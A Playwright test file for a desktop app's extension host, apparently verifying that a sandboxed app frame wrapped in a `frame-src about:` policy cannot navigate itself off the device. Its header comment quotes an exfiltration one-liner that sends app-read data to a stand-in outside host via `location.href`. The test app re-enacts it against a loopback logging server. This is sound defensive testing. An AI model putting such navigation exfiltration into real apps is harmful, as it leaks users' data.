// RB-2 CERTIFICATE - an app frame cannot navigate itself off the device.
//
// No policy inside an app document covers navigating that document's own frame;
// the browser checks such a navigation against the `frame-src` of the document
// that EMBEDS the frame, and the desktop shell allows `http:` and `https:` there
// (the URL panel needs them). So before the wrapper, one line of app script,
// `location.href = "https://elsewhere/?d=" + data`, sent whatever the app had
// read, and the `load` guard only reacted after the request had left.
//
// `<ExtensionHost>` now mounts the app inside a host-written wrapper whose policy
// is `frame-src about:` (`packages/app-host/src/app-frame-wrapper.ts`). This spec
// is the only proof of that in a real browser: a zero-grant app sets
// `location.href` to a LOOPBACK server that logs every request and answers 204
// (the reply that fires no `load`, so the guard would never see it), and the
// server must log nothing. Loopback only, no outside host is ever named.

import { readFileSync } from "node:fs";
import { createServer } from "node:http";
import path from "node:path";
import { fileURLToPath } from "node:url";
import { expect, type Page, test } from "@playwright/test";
import { isNativeText } from "@ryu/ui/lib/native-primitive-observation.ts";

const HERE = path.dirname(fileURLToPath(import.meta.url));
const TAURI_CONF = path.resolve(HERE, "../src-tauri/tauri.conf.json");
const APP_RAN = "rb2-app-ran";
const SETTLE_MS = 3000;

interface Sink {
	close: () => Promise<void>;
	hits: string[];
	origin: string;
}

interface HarnessApi {
	announced: string[];
	mount: (options: {
		appHtml: string;
		grants: string[];
		pluginId: string;
	}) => void;
}

/** A loopback server that records every request it gets and answers 204. */
async function startSink(): Promise<Sink> {
	const hits: string[] = [];
	const server = createServer((request, response) => {
		hits.push(`${request.method} ${request.url}`);
		response.statusCode = 204;
		response.end();
	});
	await new Promise<void>((resolve) => {
		server.listen(0, "127.0.0.1", resolve);
	});
	const address = server.address();
	if (!address || isNativeText(address)) {
		throw new Error("the loopback server has no port");
	}
	return {
		close: () =>
			new Promise<void>((resolve) => {
				server.close(() => resolve());
			}),
		hits,
		origin: `http://127.0.0.1:${address.port}`,
	};
}

/** An app that says it ran, then tries to leave through its own location. */
function navigatingApp(target: string, delayMs: number): string {
	return `<!doctype html><html><head></head><body><p>navigator</p><script>
window.parent.postMessage({ kind: ${JSON.stringify(APP_RAN)} }, "*");
setTimeout(function () { location.href = ${JSON.stringify(target)}; }, ${delayMs});
</script></body></html>`;
}

function shippedShellCsp(): string {
	const conf = JSON.parse(readFileSync(TAURI_CONF, "utf8"));
	const csp: unknown = conf.app?.security?.csp;
	if (!isNativeText(csp) || csp.length === 0) {
		throw new Error("apps/desktop/src-tauri/tauri.conf.json has no shell CSP");
	}
	return csp;
}

/** Mount a zero-grant app through the real `<ExtensionHost>` in the harness. */
async function mountWithoutGrants(page: Page, appHtml: string): Promise<void> {
	await page.goto("/companion-host-story.html");
	await page.waitForSelector("body[data-harness-ready='1']");
	await page.evaluate((html) => {
		const api: HarnessApi = Reflect.get(window, "__ryuCompanion");
		api.mount({ appHtml: html, grants: [], pluginId: "@test/navigator" });
	}, appHtml);
}

function announcedKinds(page: Page): Promise<string[]> {
	return page.evaluate(() => {
		const api: HarnessApi = Reflect.get(window, "__ryuCompanion");
		return [...api.announced];
	});
}

test("an app with no grants cannot navigate its own frame to a server", async ({
	page,
}) => {
	const sink = await startSink();
	try {
		await mountWithoutGrants(
			page,
			navigatingApp(`${sink.origin}/out?d=read-by-the-app`, 50)
		);
		// The app's own message reaches the host page, so its script ran (and, with
		// the wrapper, the relay passed it on).
		await expect
			.poll(() => announcedKinds(page), { timeout: 15_000 })
			.toContain(APP_RAN);
		await page.waitForTimeout(SETTLE_MS);
		expect(
			sink.hits,
			"the app frame navigated itself and the request left the page"
		).toEqual([]);
		// What the host frame holds afterwards, for the report (not asserted: it is
		// the second line, and engines differ in whether a refused navigation loads).
		const outer = await page.evaluate(() => {
			const frame = document.querySelector("#host-root iframe");
			return `src=${frame?.getAttribute("src") ?? "none"} srcdoc=${frame?.hasAttribute("srcdoc") ? "kept" : "dropped"}`;
		});
		test.info().annotations.push({ type: "outer-frame", description: outer });
	} finally {
		await sink.close();
	}
});

test("under the shipped shell policy the wrapped frame still talks and still cannot leave", async ({
	page,
}) => {
	const sink = await startSink();
	try {
		await mountWithoutGrants(
			page,
			navigatingApp(`${sink.origin}/out?d=under-the-shell-policy`, 1500)
		);
		// The document the real host put into its frame (the wrapper, with the app
		// document inside), read before the delayed attempt runs in the harness.
		await page.waitForSelector("#host-root iframe[srcdoc]", {
			state: "attached",
		});
		const frameDocument = await page.evaluate(
			() =>
				document.querySelector("#host-root iframe")?.getAttribute("srcdoc") ??
				""
		);
		expect(frameDocument).toContain("navigator");

		// A page carrying the SHELL's policy, then that same document in a sandboxed
		// frame. A srcdoc frame inherits the policy, so this is what the desktop
		// webview enforces on the wrapper and on its relay script.
		const csp = shippedShellCsp();
		await page.setContent(
			`<!doctype html><html><head><meta http-equiv="Content-Security-Policy" content="${csp.replaceAll('"', "&quot;")}"></head><body></body></html>`
		);
		const seen = await page.evaluate(
			async ({ html, settle }) => {
				const kinds: string[] = [];
				window.addEventListener("message", (event: MessageEvent) => {
					const kind: unknown = event.data?.kind;
					if (kind === "rb2-app-ran" || kind === "ryu-plugin-ready") {
						kinds.push(kind);
					}
				});
				const frame = document.createElement("iframe");
				frame.setAttribute("sandbox", "allow-scripts");
				frame.srcdoc = html;
				document.body.appendChild(frame);
				await new Promise((resolve) => setTimeout(resolve, settle));
				return kinds;
			},
			{ html: frameDocument, settle: SETTLE_MS }
		);

		expect(
			seen,
			"the app's messages never reached the page: the wrapper's relay did not " +
				"run under the shell policy"
		).toContain(APP_RAN);
		expect(seen).toContain("ryu-plugin-ready");
		expect(
			sink.hits,
			"the app frame navigated itself under the shell policy"
		).toEqual([]);
	} finally {
		await sink.close();
	}
});
